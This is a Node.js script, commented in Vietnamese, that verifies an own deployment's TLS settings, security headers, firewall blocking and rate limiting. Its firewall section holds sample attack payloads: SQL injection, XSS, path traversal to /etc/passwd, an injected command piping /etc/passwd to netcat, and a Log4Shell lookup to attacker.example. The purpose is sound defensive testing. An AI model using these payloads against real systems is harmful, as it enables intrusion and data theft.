// Kiểm tra lớp biên (TLS, tường lửa, giới hạn tần suất) của hệ thống đang chạy. Chỉ dùng với hệ thống của mình:
//   node infra/scripts/verify-edge.mjs [địa-chỉ-máy-chủ]        mặc định 127.0.0.1
// Biến môi trường: HTTP_PORT (8080), HTTPS_PORT (8443).
// Mỗi yêu cầu tấn công chỉ mang chuỗi mẫu để xem tường lửa có nhận ra không; không khai thác gì.
import https from "node:https";
import http from "node:http";
import { connect } from "node:tls";

const host = process.argv[2] ?? "127.0.0.1";
const httpPort = Number(process.env.HTTP_PORT ?? 8080);
const httpsPort = Number(process.env.HTTPS_PORT ?? 8443);
let failures = 0;

function report(ok, text) {
  if (!ok) failures += 1;
  console.log(`${ok ? "ĐẠT " : "LỖI "} ${text}`);
}

/** Dùng node:http(s) thay fetch để giữ nguyên đường dẫn (fetch tự rút gọn "../") và chấp nhận chứng chỉ tự ký. */
function request(path, { method = "GET", headers = {}, json, secure = true } = {}) {
  const body = json === undefined ? undefined : JSON.stringify(json);
  return new Promise((resolve, reject) => {
    const req = (secure ? https : http).request(
      {
        host,
        port: secure ? httpsPort : httpPort,
        path,
        method,
        rejectUnauthorized: false,
        headers: {
          "User-Agent": "Mozilla/5.0 (kiem tra lop bien)",
          Accept: "*/*",
          ...(body ? { "Content-Type": "application/json", "Content-Length": Buffer.byteLength(body) } : {}),
          ...headers,
        },
      },
      (res) => {
        const chunks = [];
        res.on("data", (chunk) => chunks.push(chunk));
        res.on("end", () => resolve({ status: res.statusCode, headers: res.headers, text: Buffer.concat(chunks).toString() }));
      },
    );
    req.on("error", reject);
    req.end(body);
  });
}

const blocked = (response) => response.status === 403 && response.text.includes("tường lửa");
const pause = (ms) => new Promise((resolve) => setTimeout(resolve, ms));

console.log("1. TLS");
const tls = (version) =>
  new Promise((resolve) => {
    // SECLEVEL=0: để máy khách chịu đề nghị TLS cũ, nhờ vậy việc từ chối (nếu có) là do máy chủ.
    const socket = connect({ host, port: httpsPort, minVersion: version, maxVersion: version, ciphers: "DEFAULT@SECLEVEL=0", rejectUnauthorized: false });
    socket.once("secureConnect", () => {
      const cipher = socket.getCipher().standardName;
      socket.destroy();
      resolve(cipher);
    });
    socket.once("error", () => resolve(null));
  });
for (const version of ["TLSv1.3", "TLSv1.2"]) {
  const cipher = await tls(version);
  report(cipher !== null, `${version} được chấp nhận (${cipher})`);
}
for (const version of ["TLSv1.1", "TLSv1"]) report((await tls(version)) === null, `${version} bị từ chối`);

console.log("2. Header bảo mật");
const home = await request("/");
report(home.status === 200, `trang chủ qua HTTPS trả ${home.status}`);
report(home.headers["x-content-type-options"] === "nosniff" && Boolean(home.headers["x-frame-options"]), "có nosniff và X-Frame-Options");
report(/^max-age=\d+$/.test(home.headers["strict-transport-security"] ?? ""), `HSTS qua HTTPS: ${home.headers["strict-transport-security"]}`);
report(!/\d/.test(home.headers.server ?? ""), `không lộ phiên bản máy chủ (Server: ${home.headers.server ?? "không có"})`);

console.log("3. Tường lửa chặn tấn công mẫu");
const attacks = [
  ["SQL injection (tham số)", "/api/v1/campaigns?search=" + encodeURIComponent("1' OR '1'='1' UNION SELECT password FROM users-- -")],
  ["XSS (tham số)", "/tim-kiem?q=" + encodeURIComponent("<script>alert(document.cookie)</script>")],
  ["Đọc file hệ thống", "/api/v1/media/..%2f..%2f..%2fetc%2fpasswd"],
  ["Chèn lệnh", "/api/v1/campaigns?search=" + encodeURIComponent("; cat /etc/passwd | nc 10.0.0.1 4444")],
  ["Log4Shell (header)", "/", { headers: { "X-Api-Version": "${jndi:ldap://attacker.example/a}" } }],
  ["Công cụ dò quét", "/", { headers: { "User-Agent": "sqlmap/1.8#stable" } }],
  ["SQL injection (JSON)", "/api/v1/auth/check-email", { method: "POST", json: { email: "a' UNION SELECT name, password_hash FROM users WHERE '1'='1" } }],
  ["XSS (JSON)", "/api/v1/comments", { method: "POST", json: { content: "<img src=x onerror=alert(1)>" } }],
];
for (const [name, path, options] of attacks) {
  const response = await request(path, options);
  report(blocked(response), `${name} → ${response.status}`);
}

console.log("4. Nội dung hợp lệ không bị chặn nhầm");
const story =
  "<h2>Vì sao chúng tôi cần bạn?</h2><p>Điểm trường Phiêng Cà có 42 em; mùa mưa, mái tôn dột &amp; lớp học phải nghỉ. " +
  '"Cháu muốn đi học" – em Páo nói.</p><ul><li>Mái tôn: 25.000.000&nbsp;₫ (50%)</li><li>Công thợ: 10 triệu</li></ul>' +
  '<p><img src="/api/v1/media/anh.webp" alt="Lớp học"> Xem thêm tại <a href="https://example.org/truong?a=1&b=2">đây</a>.</p>';
const legitimate = [
  ["Mật khẩu có ký tự đặc biệt", "/api/v1/auth/login", { method: "POST", json: { email: "nguoidung@example.com", password: "' OR 1=1;-- <Gop>Mam#2026" } }],
  ["Câu chuyện dự án HTML", "/api/v1/campaigns", { method: "POST", json: { title: "Thay mái lớp học bản Phiêng Cà", description: story, goalAmount: 60000000 } }],
  ["Bài cập nhật HTML", "/api/v1/campaigns/abc/posts", { method: "POST", json: { title: "Tuần 1", content: story } }],
  ["Bình luận tiếng Việt", "/api/v1/comments", { method: "POST", json: { content: "Chúc dự án thành công! Mình ủng hộ 200k; nhờ nhóm cập nhật & gửi hóa đơn nhé :) <3" } }],
  ["Tìm kiếm có dấu", "/api/v1/campaigns?search=" + encodeURIComponent("trẻ em vùng cao & học bổng 50%")],
  ["Sửa bằng PATCH", "/api/v1/users/me", { method: "PATCH", json: { name: "Nguyễn Thị Ánh Tuyết", phone: "0901234567" } }],
  ["Điều hướng của Next.js", "/du-an?_rsc=1a2b3", { headers: { RSC: "1", "Next-Router-State-Tree": encodeURIComponent('["",{"children":["du-an",{"children":["__PAGE__",{}]}]},null,null,true]') } }],
];
for (const [name, path, options] of legitimate) {
  const response = await request(path, options);
  report(!blocked(response) && response.status !== 429, `${name} → ${response.status} (không phải do tường lửa)`);
}

console.log("5. Giới hạn tần suất ở Nginx");
await pause(1000);
const flood = await Promise.all(Array.from({ length: 300 }, () => request("/api/v1/health")));
const limited = flood.filter((response) => response.status === 429).length;
report(limited > 0 && limited < 300, `300 yêu cầu dồn một lúc: ${300 - limited} qua, ${limited} bị 429`);
await pause(6000);
report((await request("/api/v1/health")).status === 200, "hết dồn dập thì truy cập lại bình thường");

console.log(failures === 0 ? "\nTất cả đều đạt." : `\n${failures} mục không đạt.`);
process.exitCode = failures === 0 ? 0 : 1;
